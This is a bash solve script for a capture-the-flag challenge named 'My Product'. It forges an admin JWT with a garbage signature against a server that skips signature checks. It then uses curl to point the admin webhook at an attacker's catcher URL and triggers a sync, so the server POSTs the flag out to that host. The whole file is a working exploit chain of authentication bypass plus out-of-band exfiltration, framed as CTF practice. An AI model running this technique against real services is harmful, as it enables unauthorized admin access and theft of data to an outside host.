#!/usr/bin/env bash
# themCTF 2026 - My Product
# Forge an admin JWT (signature is never checked), point the admin
# integrations webhook at our catcher, then trigger the sync so the
# server POSTs the flag to us out-of-band.

set -euo pipefail

TGT="${1:?usage: ./solve.sh <target-base-url> <catcher-url>}"
CATCH="${2:?usage: ./solve.sh <target-base-url> <catcher-url>}"

# header {"alg":"HS256","typ":"JWT"} + payload {"sub":"1","username":"admin"}
# base64url-encoded, with an arbitrary/garbage signature segment -- the
# server decodes with verify_signature=False, so it never checks it.
TOK="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwidXNlcm5hbWUiOiJhZG1pbiJ9.Zm9yZ2Vk"

echo "[*] Setting webhook to catcher: $CATCH"
curl -s -b "hv_session=$TOK" -d "webhook_url=$CATCH" "$TGT/admin/integrations" -o /dev/null

echo "[*] Triggering sync (flag is POSTed to the catcher, not returned here)"
curl -s -b "hv_session=$TOK" -X POST "$TGT/admin/integrations/sync"

echo
echo "[*] Check your catcher for a JSON POST containing the flag."
